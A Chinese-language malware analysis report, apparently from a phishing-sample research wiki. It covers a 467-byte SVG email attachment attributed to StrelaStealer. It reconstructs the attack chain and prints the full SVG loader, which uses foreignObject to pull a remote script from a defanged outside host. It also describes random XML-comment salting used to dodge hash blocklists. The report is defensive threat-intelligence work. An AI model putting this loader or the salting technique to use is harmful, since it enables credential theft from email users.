# [sample] StrelaStealer 极简 467 字节多态 XML 注释加盐 SVG 外链加载样本（Rechnung_03.05.2025_40000304494.svg · 3ded706c）

* **攻击类型**：其他用户行为诱骗（Web SVG `<foreignObject>` 外链脚本加载器） · 剥离本地图形与可见文本的极简 `467` 字节 SVG 附件，结合首尾 `16` 位随机字母数字 XML 注释加盐绕过哈希黑名单，在浏览器打开后通过 `<foreignObject>` 嵌套 XHTML 加载外域脚本
* **活跃时间与地区**：2025-07-17 首次捕获（MalwareBazaar，原始关联文件名 `Rechnung_03.05.2025_40000304494.svg`；同日同构批量投递变种另见 `c10f0da2`、`408d82bc`，分别指向 `zebloexpress[.]com` 与 `yourhandymanmn[.]com`） · 面向德语商业邮箱受众（依原始关联文件名语义）；原档案未披露具体受害机构数量与经济损失金额
* **涉事软件与样本**：
  * **样本文件名与实测体积**：原始归档关联文件名 `Rechnung_03.05.2025_40000304494.svg`（原档案题注曾记作 `456` 字节，本地落盘文件字节级实测为 `467` 字节、`11` 行纯 XML 文本，不含任何矢量绘图元素、`<form>` 或密码输入框）
  * **恶意家族与情报标签**：`StrelaStealer`（据外部情报归属，针对 Outlook 与 Thunderbird 邮箱客户端凭据）
  * **外链脚本地址（已去活）**：`hxxps://yusefs[.]com/?u=script`（声明 SVG 命名空间 `http://www.w3.org/2000/svg` 与 XHTML 命名空间 `http://www.w3.org/1999/xhtml`）
  * **随机 XML 注释盐值**：`k1bh1fq27abam1sn`、`pz51ihcs1nfimnhy`
  * **SHA-256**：`3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer_3ded706cb566_3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer_3ded706cb566befe.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：德语发票命名与一邮一盐 SVG 附件投递

* **行为序列与强迫交互**：
  1. 攻击者以德语催款发票命名格式 `Rechnung_03.05.2025_40000304494.svg`（MalwareBazaar 关联交付名，意为“发票 03.05.2025”）批量投递邮件附件，依托常规矢量图扩展名绕过可执行文件与宏文档扫描。
  2. 为实现“一邮一哈希”，生成器在文件首尾各插入一条 `16` 位随机字母数字 XML 注释（`<!-- k1bh1fq27abam1sn -->` 与 `<!-- pz51ihcs1nfimnhy -->`）；对比同日捕获的同构变种 `c10f0da2` 与 `408d82bc`，三者内部结构一致，仅替换随机注释盐值与被控外链域名，从而低成本规避基于文件哈希的邮件网关阻断。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 外部情报记录显示该样本以德语发票样式文件名 `Rechnung_03.05.2025_40000304494.svg`（意为“发票 03.05.2025”）实施邮件附件诱骗；本地 `467` 字节实样内部无任何德语正文或界面按钮文本。

#### 阶段 2：浏览器渲染 SVG 触发 `<foreignObject>` 外域脚本加载

* **行为序列与强迫交互**：
  1. 收件人点击或双击打开 `.svg` 附件后，系统默认调用浏览器对其进行解析渲染。
  2. 实样内部完全剥离了所有 `<path>`、`<rect>` 等矢量绘制节点，仅通过 `<foreignObject class="node" x="0" y="0" width="100%" height="100%">` 内嵌 `<body xmlns="http://www.w3.org/1999/xhtml">`，并立即经 `<script src="hxxps://yusefs[.]com/?u=script">` 向外部主机请求远程脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `467` 字节文件无可见正文或提示界面，呈现内容完全由远端 `?u=script` 下发）。

#### 阶段 3：远端动态渲染与 `StrelaStealer` 投递边界

* **行为序列与强迫交互**：
  1. 浏览器执行远端 `?u=script` 返回的动态脚本后，在客户端侧按远程配置渲染高仿文档提示页或直接触发二阶段加密 ZIP/DLL 载荷下载，最终部署 `StrelaStealer` 窃取本机 Outlook 与 Thunderbird 等邮箱客户端的账号与密码凭据（依据原档案情报关联）。
  2. 静态分析边界说明：本地 `467` 字节 `.svg` 实样经完整静态核验，仅包含单一外链 `<script>` 加载结构，自身不含登录表单、密码输入框或本地二阶段下载器；`Rechnung_*.svg` 交付文件名与 `StrelaStealer` 家族归属源自外部归档元数据，远端 `yusefs[.]com/?u=script` 的实际响应脚本未包含在本地单文件样本内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远端 `?u=script` 响应体未包含在本地样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **极简 XML 注释加盐与 `<foreignObject>` 外链加载结构**：
  * 本地实样全文共 `11` 行、`467` 字节，无矢量图路径且采用零冗余属性与首尾随机盐注释结构（以下已对加载域名去活）：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <!-- k1bh1fq27abam1sn -->
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
      <script src="hxxps://yusefs[.]com/?u=script"></script>
    </body>
  </foreignObject>
  <!-- pz51ihcs1nfimnhy -->
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 SVG 实样静态逆向整理；实样内声明标准 XHTML 命名空间 [http://www.w3.org/1999/xhtml](http://www.w3.org/1999/xhtml) 并使用 `https://` 协议外链拉取脚本，原档案未另附独立外部报告 URL）。
* **真实下载样本**：
  * **来源池与元数据**：`live_malwarebazaar` · 家族 `StrelaStealer` · 原档案关联文件名 `Rechnung_03.05.2025_40000304494.svg`（首次捕获 `2025-07-17`）
  * **SHA-256**：`3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer_3ded706cb566_3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer_3ded706cb566befe.svg`
  * **本地历史归档路径**：[3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/3ded706cb566befe/3ded706cb566befe72cabf1355268081671d6fc072e5dfc2a54d8bc17f8fad79.svg)
